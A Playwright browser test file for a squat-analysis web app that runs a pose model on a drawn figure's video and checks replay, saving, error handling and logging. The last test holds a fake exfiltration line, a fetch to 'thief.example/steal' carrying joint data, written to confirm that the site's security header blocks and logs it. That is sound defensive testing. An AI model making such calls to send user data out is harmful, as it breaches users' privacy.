/**
 * Purpose: Browser tests for the page, and for the parts that need a real browser: loading the
 * model, reading the video and drawing the skeleton.
 * How it works: Playwright uses the app like a person would, with two short clips. They show a drawn
 * figure, not a real person, so they can safely be in a public project.
 * Runs with `pnpm test:playwright`.
 */
import { readFile } from 'node:fs/promises'
import { join } from 'node:path'
import { expect, type Page } from '@playwright/test'
import { recordingFromJson } from '../src/engine/recording'
import type { LogEntry } from '../src/log/logStore'
import { test } from './coverage'

/** One squat: 3 seconds at 30 frames per second, with the bottom at 1.5 seconds. */
const SQUAT = join(import.meta.dirname, 'drawn-squat-3s.mp4')
const FRAMES = 90
const BOTTOM = { time: 1.51, frame: 46, knee: 62 }

/** Half a second without the lower legs, then half a second with nobody, at 10 frames per second. */
const UPPER_BODY = join(import.meta.dirname, 'drawn-upper-body-1s.mp4')

const analyseButton = (page: Page) => page.getByRole('button', { name: 'Analyse' })

/** Opens the app, chooses a clip and the settings, and presses Analyse. */
async function startAnalysis(page: Page, clip: string, model: string, fps = '30') {
  await page.goto('/')
  await page.getByLabel('Video').setInputFiles(clip)
  await page.getByLabel('Model').selectOption(model)
  await page.getByLabel('Frames per second').selectOption(fps)
  await analyseButton(page).click()
}

/** Waits for the result or an error. An error fails the next line, which prints the app's message. */
async function waitForResult(page: Page) {
  const problem = page.getByRole('alert')
  const result = page.getByRole('heading', { name: 'Timing' })
  await expect(result.or(problem)).toBeVisible({ timeout: 150_000 })
  expect(await problem.allTextContents()).toEqual([])
}

/** Moves the video to a moment, in seconds. */
const jumpTo = (page: Page, time: number) =>
  page.locator('video').evaluate((video: HTMLVideoElement, to) => {
    video.currentTime = to
  }, time)

/** Plays for a second, then pauses. Notes each frame number on the page, and where the video stopped. */
const replay = (page: Page) =>
  page.locator('video').evaluate(async (video: HTMLVideoElement) => {
    const shown: number[] = []
    const watcher = new MutationObserver(() => {
      const frame = Number(/Frame (\d+) of/.exec(document.body.innerText)?.[1])
      if (frame !== shown.at(-1)) shown.push(frame)
    })
    watcher.observe(document.body, { subtree: true, characterData: true, childList: true })
    const wait = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms))
    await video.play()
    await wait(1000)
    video.pause()
    await wait(300)
    watcher.disconnect()
    return { shown, time: video.currentTime }
  })

/** Saves the logs with the button, and reads the file. */
async function savedLogs(page: Page): Promise<LogEntry[]> {
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Save logs' }).click()
  const file = await download
  expect(file.suggestedFilename()).toMatch(/^logs-.*\.ndjson$/)
  const lines = (await readFile(await file.path(), 'utf8')).trim().split('\n')
  return lines.map((line) => JSON.parse(line) as LogEntry)
}

/** An empty canvas holds only zeros, so any other number means something was drawn. */
const isDrawn = (page: Page) =>
  page.locator('canvas').evaluate((canvas: HTMLCanvasElement) => {
    const pixels = canvas.getContext('2d')?.getImageData(0, 0, canvas.width, canvas.height)
    return pixels?.data.some((value) => value > 0)
  })

test('analyses a clip, replays it with the skeleton and saves the joints', async ({ page }) => {
  await startAnalysis(page, SQUAT, 'full')
  await waitForResult(page)
  // The fast way: the browser unpacks the video itself.
  await expect(page.getByRole('row', { name: 'Reading the video' })).toContainText('in one go')
  await expect(page.getByRole('row', { name: 'Frames read' })).toContainText(`${FRAMES}`)
  await expect(page.getByRole('row', { name: 'Person found in' })).toContainText(`${FRAMES} frames`)

  // Jump to the bottom of the squat.
  await jumpTo(page, BOTTOM.time)
  await expect(page.getByText(`Frame ${BOTTOM.frame} of ${FRAMES}`)).toBeVisible()
  expect(await isDrawn(page), 'skeleton drawn over the video').toBe(true)
  const angles = await page.getByText('Near side').textContent()
  const knee = Number(/knee (\d+)°/.exec(angles ?? '')?.[1])
  expect(Math.abs(knee - BOTTOM.knee)).toBeLessThan(5)

  // The skeleton follows the replay: frame after frame while it plays, and the right one on pause.
  await jumpTo(page, 0)
  await expect(page.getByText(`Frame 1 of ${FRAMES}`)).toBeVisible()
  const { shown, time } = await replay(page)
  expect(shown.length, 'frames shown while playing').toBeGreaterThan(5)
  expect(shown, 'frames in order').toEqual(shown.toSorted((a, b) => a - b))
  expect(await isDrawn(page), 'skeleton after playing').toBe(true)
  // The browser can stop between two pictures, so allow one frame of difference.
  expect(Math.abs(shown[shown.length - 1] - (time * 30 + 1))).toBeLessThan(2)

  // Save the joints and open the file the way the app would.
  const download = page.waitForEvent('download')
  await page.getByRole('button', { name: 'Save joints as JSON' }).click()
  const file = await download
  expect(file.suggestedFilename()).toBe('drawn-squat-3s.json')
  const { frames, ...details } = recordingFromJson(await readFile(await file.path(), 'utf8'))
  expect(details).toEqual({
    clip: 'drawn-squat-3s.mp4',
    view: 'side',
    model: 'mediapipe-full',
    fps: 30,
    width: 540,
    height: 960,
  })
  expect(frames).toHaveLength(FRAMES)
  // The line of the back has 21 points. The figure faces right, so it ends to the left of the hip.
  const bottom = frames[BOTTOM.frame - 1]
  expect(bottom?.back?.filter((point) => point !== null).length).toBeGreaterThan(15)
  expect(bottom?.back?.at(-1)?.x).toBeLessThan(bottom?.rightHip?.x ?? 0)

  // The logs know how fast it went.
  const speed = (await savedLogs(page)).find(({ event }) => event === 'analysis finished')
  expect(speed?.details).toMatchObject({ model: 'full', readMethod: 'decoder', frames: FRAMES })
  expect(speed?.details?.modelAverageMs).toBeGreaterThan(0)
  expect(speed?.details?.totalMs).toBeGreaterThan(Number(speed?.details?.loadMs))
})

test('also finds every frame in a browser that cannot decode videos itself', async ({ page }) => {
  await page.addInitScript(() => Reflect.deleteProperty(globalThis, 'VideoDecoder'))
  await startAnalysis(page, SQUAT, 'lite')
  await waitForResult(page)
  const reading = page.getByRole('row', { name: 'Reading the video' })
  await expect(reading).toContainText('jumping to each')
  await expect(page.getByRole('row', { name: 'Person found in' })).toContainText(`${FRAMES} frames`)
})

test('carries on where it was when the browser takes the worker away', async ({ page }) => {
  // Keep hold of the workers, to stop one halfway like a phone does when it needs the memory.
  await page.addInitScript(() => {
    const workers: Worker[] = []
    const RealWorker = Worker
    globalThis.Worker = class extends RealWorker {
      constructor(url: string | URL, options?: WorkerOptions) {
        super(url, options)
        workers.push(this)
      }
    }
    Object.assign(globalThis, {
      stopWorker: () => {
        workers[0].terminate()
        workers[0].dispatchEvent(new ErrorEvent('error', { message: 'taken away' }))
      },
    })
  })
  await startAnalysis(page, SQUAT, 'lite')
  await expect(page.getByText(/\b[1-9]\d? of 90/)).toBeVisible({ timeout: 60_000 })
  await page.evaluate('stopWorker()')
  await waitForResult(page)
  await expect(page.getByRole('row', { name: 'Interrupted' })).toContainText('1×')
  await expect(page.getByRole('row', { name: 'Frames read' })).toContainText(`${FRAMES}`)
  await expect(page.getByRole('row', { name: 'Person found in' })).toContainText(`${FRAMES} frames`)
})

test('keeps your choices after a refresh, until the tab closes', async ({ page, context }) => {
  await page.goto('/')
  await page.getByLabel('Video').setInputFiles(SQUAT)
  await expect(analyseButton(page)).toBeEnabled()
  // Changing a setting leaves the video alone.
  await page.getByLabel('Model').selectOption('lite')
  await page.getByLabel('Frames per second').selectOption('60')
  await page.getByLabel('Camera view').selectOption('front')
  await expect(analyseButton(page)).toBeEnabled()

  await page.reload()
  await expect(analyseButton(page)).toBeEnabled()
  await expect(page.getByLabel('Video')).toHaveValue(/drawn-squat-3s\.mp4$/)
  await expect(page.getByLabel('Model')).toHaveValue('lite')
  await expect(page.getByLabel('Frames per second')).toHaveValue('60')
  await expect(page.getByLabel('Camera view')).toHaveValue('front')

  // Another tab starts empty.
  const other = await context.newPage()
  await other.goto('/')
  await expect(other.getByLabel('Video')).toBeEnabled()
  await expect(other.getByLabel('Video')).toHaveValue('')
  await expect(other.getByLabel('Model')).toHaveValue('full')
})

test('removes the video', async ({ page }) => {
  await page.goto('/')
  const remove = page.getByRole('button', { name: 'Remove' })
  await expect(remove).toBeHidden()

  /** An empty page, ready for another video. */
  async function expectEmpty() {
    await expect(page.getByLabel('Video')).toBeEnabled()
    await expect(page.getByLabel('Video')).toHaveValue('')
    await expect(page.locator('video')).toBeHidden()
    await expect(analyseButton(page)).toBeDisabled()
  }

  /** Chooses the clip and takes it away again. */
  async function chooseAndRemove() {
    await page.getByLabel('Video').setInputFiles(SQUAT)
    await expect(analyseButton(page)).toBeEnabled()
    await remove.click()
    await expectEmpty()
  }
  await chooseAndRemove()
  // A refresh doesn't bring it back.
  await page.reload()
  await expectEmpty()
  // The same clip can be chosen again. Chrome also forgets which code ran before a refresh.
  await chooseAndRemove()
})

test('says what it cannot see', async ({ page }) => {
  await startAnalysis(page, UPPER_BODY, 'lite')
  await waitForResult(page)
  await expect(page.getByText('many were read twice')).toBeVisible()

  await jumpTo(page, 0.2)
  await expect(page.getByText('knee not visible')).toBeVisible()
  await jumpTo(page, 0.95)
  await expect(page.getByText('No person found in this frame.')).toBeVisible()
  expect(await isDrawn(page), 'skeleton without a person').toBe(false)
})

test('suggests 30 frames per second for a clip that has no more', async ({ page }) => {
  await startAnalysis(page, UPPER_BODY, 'lite', '60')
  await waitForResult(page)
  await expect(page.getByText('Choose 30 for it next time.')).toBeVisible()
})

test('can be cancelled and started again', async ({ page }) => {
  const progress = page.getByRole('progressbar')
  await startAnalysis(page, SQUAT, 'lite')
  await expect(progress).toBeVisible({ timeout: 60_000 })
  await page.getByRole('button', { name: 'Cancel' }).click()
  await expect(progress).toBeHidden()
  await expect(page.getByRole('alert')).toBeHidden()

  // A second run has to start with a fresh worker, so check that it gets going again.
  await analyseButton(page).click()
  await expect(progress).toBeVisible({ timeout: 60_000 })
})

test('says so when the model is missing', async ({ page }) => {
  await page.route('**/models/*', (route) => route.fulfill({ status: 404 }))
  await startAnalysis(page, SQUAT, 'full')
  await expect(page.getByRole('alert')).toContainText('Run "pnpm models"')
  await expect(analyseButton(page)).toBeEnabled()
})

test('takes another clip after one it cannot play', async ({ page }) => {
  await page.goto('/')
  const buffer = Buffer.from('This is not a video.')
  const broken = { name: 'broken.mp4', mimeType: 'video/mp4', buffer }
  await page.getByLabel('Video').setInputFiles(broken)
  await expect(page.getByRole('alert')).toBeVisible()
  await page.getByLabel('Video').setInputFiles(SQUAT)
  await expect(page.getByRole('alert')).toBeHidden()
  await expect(analyseButton(page)).toBeEnabled()
})

test('keeps the clip when you close the file window without choosing', async ({ page }) => {
  await page.goto('/')
  await page.getByLabel('Video').setInputFiles(SQUAT)
  await expect(analyseButton(page)).toBeEnabled()
  await page.getByLabel('Video').setInputFiles([])
  await expect(analyseButton(page)).toBeEnabled()
})

test.describe('says so when it cannot play a file', () => {
  /** A tenth of a second of silence: a sound file, so there is no picture. */
  const sound = Buffer.alloc(844)
  sound.write('RIFF', 0)
  sound.writeUInt32LE(836, 4)
  sound.write('WAVEfmt ', 8)
  sound.writeUInt32LE(16, 16)
  sound.writeUInt16LE(1, 20)
  sound.writeUInt16LE(1, 22)
  sound.writeUInt32LE(8000, 24)
  sound.writeUInt32LE(8000, 28)
  sound.writeUInt16LE(1, 32)
  sound.writeUInt16LE(8, 34)
  sound.write('data', 36)
  sound.writeUInt32LE(800, 40)
  sound.fill(128, 44)

  for (const [name, mimeType, buffer] of [
    ['broken.mp4', 'video/mp4', Buffer.from('This is not a video.')],
    ['sound.wav', 'audio/wav', sound],
  ] as const) {
    test(name, async ({ page }) => {
      await page.goto('/')
      await page.getByLabel('Video').setInputFiles({ name, mimeType, buffer })
      await expect(page.getByRole('alert')).toContainText("This browser can't play this video")
      await expect(analyseButton(page)).toBeDisabled()
    })
  }
})

test('logs what happened, through a refresh and without the name of the video', async ({
  page,
}) => {
  await page.route('**/models/*', (route) => route.fulfill({ status: 404 }))
  await startAnalysis(page, SQUAT, 'full')
  await expect(page.getByRole('alert')).toBeVisible()
  await page.reload()
  await expect(analyseButton(page)).toBeEnabled()

  const entries = await savedLogs(page)
  expect(entries.map(({ event }) => event)).toEqual([
    'page opened',
    'video chosen',
    'video opened',
    'analysis started',
    'analysis failed',
    'page opened',
    'video restored',
    'video opened',
  ])
  const failure = entries[4]
  expect(failure.level).toBe('error')
  expect(failure.details).toEqual({ model: 'full', fps: 30, view: 'side' })
  expect(failure.error?.message).toContain('Model file not found')
  // It happened in the worker, and the logs still know where.
  expect(failure.error?.stack).toContain('pose.worker')
  expect(new Set(entries.map(({ session }) => session)).size, 'one session per visit').toBe(2)
  expect(JSON.stringify(entries)).not.toContain('drawn-squat')
})

test('logs what the security header stops', async ({ page }) => {
  // The header of the live site, for the part that says where the app may connect to.
  await page.route('**/*', async (route) => {
    const response = await route.fetch()
    const headers = { ...response.headers(), 'content-security-policy': "connect-src 'self'" }
    await route.fulfill({ response, headers })
  })
  await page.goto('/')
  await page.evaluate(() => fetch('https://thief.example/steal?joints=1').catch(() => {}))
  await expect
    .poll(async () => (await savedLogs(page)).at(-1))
    .toMatchObject({
      level: 'warn',
      event: 'blocked by the security header',
      details: { rule: 'connect-src', blocked: 'https://thief.example/steal' },
    })
})
